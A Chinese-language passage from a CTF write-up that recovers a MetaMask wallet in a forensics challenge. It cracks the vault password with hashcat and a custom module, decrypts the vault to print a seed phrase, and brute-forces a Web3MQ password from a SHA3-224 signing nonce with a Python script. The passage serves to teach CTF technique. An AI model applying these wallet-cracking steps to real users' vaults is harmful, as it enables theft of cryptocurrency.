{"data":"WT5WJKyy+Ol+hgVsSKViRytzII2INhhftI5RJlgvuNuLx/MxDXMZtaIxfNeC/7LnvcfgitrTcQCQBh5ULv8AemL6SFSjzcACNrlCRIcppYmUFuMp6clW7nUi+My0Rj521yd/kwmLuHNToIRiACSezzLAWHkLXnZuvtDX2zyRvISZ0AQBseFXBecB0xKa0hcdoGsxBRBnK0vPvFf8b9TGfFAB7Qefh2O8GrFqzc40qX42gCgs+gVe0uq0A6SUSMKlwomMSfGQZJt6xfwMBZy8Or0kO0+D2Bjj0AgyIZaOeQ6S8IL/zcfO5Qi+gFaGpo6sGVOk1Yiu9+8enZvOuUW5IiIgydrzFKRixEMClAPa9MLDt3cksq52DxzorFLN8vYBqFY39DYQdSebg0HC6+Ww7XMz+b8FFKLqxLroar8F8IxP9WE1BHDIiT7mOcrUZnKW+W1Mmq6vbz+XuHmpz46OR8oD1KjwRVWV61qvTf7sg2H56fxbGrzjml89HATckwPrJ0cEwTAQcIkPZOA/DuuWsoHr6X6U4jYWJ+qwJFKYMIbwSWIdOmXKhb3kuJIS1YZzRCqHNJ0opudN6sRVOf/+nRp6wC4ww8LRTK1e1KTJ3aHdna7mIOJzMMO/0U0Gn9EDb4EMrK5XMzuZB0UaOR+9YmQaTUKGAQRNLVHMpdMgLQkVnxbZp4bIJiTRpXaKbIip+am9HAy4uq47vkY7ql72tQ5E4x9Ipkx4dKXF6ppiBBip6ag6QQ==","iv":"fPymLoml7KKyZ5wdqwylqg==","keyMetadata":{"algorithm":"PBKDF2","params":{"iterations":600000}},"salt":"xN8qVOAe6KF+JTti1cOyGNBNdSWTlumu1YQi2A4GcbU="}
```

由于documents里面发现了密码字典，于是直接使用metamask2hashcat.py得到密码hash

```
$metamask$xN8qVOAe6KF+JTti1cOyGNBNdSWTlumu1YQi2A4GcbU=$fPymLoml7KKyZ5wdqwylqg==$WT5WJKyy+Ol+hgVsSKViRytzII2INhhftI5RJlgvuNuLx/MxDXMZtaIxfNeC/7LnvcfgitrTcQCQBh5ULv8AemL6SFSjzcACNrlCRIcppYmUFuMp6clW7nUi+My0Rj521yd/kwmLuHNToIRiACSezzLAWHkLXnZuvtDX2zyRvISZ0AQBseFXBecB0xKa0hcdoGsxBRBnK0vPvFf8b9TGfFAB7Qefh2O8GrFqzc40qX42gCgs+gVe0uq0A6SUSMKlwomMSfGQZJt6xfwMBZy8Or0kO0+D2Bjj0AgyIZaOeQ6S8IL/zcfO5Qi+gFaGpo6sGVOk1Yiu9+8enZvOuUW5IiIgydrzFKRixEMClAPa9MLDt3cksq52DxzorFLN8vYBqFY39DYQdSebg0HC6+Ww7XMz+b8FFKLqxLroar8F8IxP9WE1BHDIiT7mOcrUZnKW+W1Mmq6vbz+XuHmpz46OR8oD1KjwRVWV61qvTf7sg2H56fxbGrzjml89HATckwPrJ0cEwTAQcIkPZOA/DuuWsoHr6X6U4jYWJ+qwJFKYMIbwSWIdOmXKhb3kuJIS1YZzRCqHNJ0opudN6sRVOf/+nRp6wC4ww8LRTK1e1KTJ3aHdna7mIOJzMMO/0U0Gn9EDb4EMrK5XMzuZB0UaOR+9YmQaTUKGAQRNLVHMpdMgLQkVnxbZp4bIJiTRpXaKbIip+am9HAy4uq47vkY7ql72tQ5E4x9Ipkx4dKXF6ppiBBip6ag6QQ==
```

注意metamask官方更新了加密策略，用hashcat里面内置的模式已经无法破解现在的密码了，需要取下载有人做好的版本，比如

```
https://github.com/flyinginsect271/MetamaskHashcatModule
```

然后放进hashcat的modules文件夹中

爆破即可

```
hashcat -a 0 -m 26650 1.txt ./passwords.txt --force
```

稍作等待，得到密码:

```
silversi
```

然后使用metamask官方的解密网站：<https://metamask.github.io/vault-decryptor/>

就得到助记词

```
acid happy olive slim crane avoid there cave umbrella connect rain vessel
```

于是就可以直接在本地的metamask中重置密码导入钱包

至此第一部分就结束了，已经成功的导入了钱包，然后就是对于idb进一步的挖掘。

于是就可以发现其中的web3mq相关的消息，了解后可得知这是一个链上通信的snap

如果你仔细去翻idb，可以发现其中有这样几条消息

![](./images/02.webp)

可以发现是进行了签名操作，这里可以对消息进行解密

![](./images/03.webp)

![](./images/04.webp)

![](./images/05.webp)

由于web3mq是开源的，所以对于这些格式都可以在源码中找到对应的代码，这里有用的是第一张图里的消息，你可以在这里找到它

```
https://github.com/Generative-Labs/Web3MQ-Snap/blob/fc18f84e653070f8914f5058ab870a6ef04d3ee8/packages/snap/src/register/index.ts#L204
```

即

```
  getMainKeypairSignContent = async (
    options: GetMainKeypairParams,
  ): Promise<GetSignContentResponse> => {
    const { password, did_value, did_type } = options;
    const keyIndex = 1;
    const keyMSG = `${did_type}:${did_value}${keyIndex}${password}`;

    const magicString = Uint8ToBase64String(
      new TextEncoder().encode(sha3_224(`$web3mq${keyMSG}web3mq$`)),
    );

    const signContent = `Signing this message will allow this app to decrypt messages in the Web3MQ protocol for the following address: ${did_value}. This won’t cost you anything.

If your Web3MQ wallet-associated password and this signature is exposed to any malicious app, this would result in exposure of Web3MQ account access and encryption keys, and the attacker would be able to read your messages.

In the event of such an incident, don’t panic. You can call Web3MQ’s key revoke API and service to revoke access to the exposed encryption key and generate a new one!

Nonce: ${magicString}`;

    return { signContent };
  };
```

仔细看看其实nonce大有来头，其格式如下

```
sha3_224(`$web3mq${did_type}:${did_value}${keyIndex}${password}web3mq$`)
```

通过更多源码，我们可以知道信息如下

```
did_type = "eth"
did_value = wallet_address
keyIndex = 1
password 未知
```

钱包地址可以看到是0xd1Abc6113bDa0269129c0fAa2Bd0C9c1bb512Be6，注意这里需要转变成全小写。所以说在这里未知的只有password，只要进行爆破就够了，而且是sha3-224可以爆破的非常快，编写脚本如下

```
import hashlib
import base64

def sha3_224(string):
    sha3 = hashlib.sha3_224()
    string = "$web3mqeth:0xd1abc6113bda0269129c0faa2bd0c9c1bb512be61"+string+"web3mq$"
    sha3.update(string.encode())
    return sha3.hexdigest()

def bruteforce_sha3_224(target_hash, wordlist):
    for word in wordlist:
        computed_hash = sha3_224(word)
        if computed_hash == target_hash:
            return word
    return None

target_Nonce = "Mzk2ZDBiNTVmZjkyMGRkYTVkNTFjMTQ3ODU4YTM1NDc4ZGE1NjExMTllYmRiYWE4MzQyM2M3YzI="
target_hash = base64.b64decode(target_Nonce).decode()
wordlist = open("passwords.txt", "r").read().split("\n")
print("target_hash: ", target_hash)
original_string = bruteforce_sha3_224(target_hash, wordlist)
if original_string:
    print(f"Found original string: {original_string}")
else:
    print("No match found in the wordlist.")
```

运行代码即可得到密码：

```
stanley1
```

至此，就已经完成了题目的所有部分，最后只需要登陆web3mq，点一下左下角的按钮，查看聊天记录即可

![](./images/06.webp)
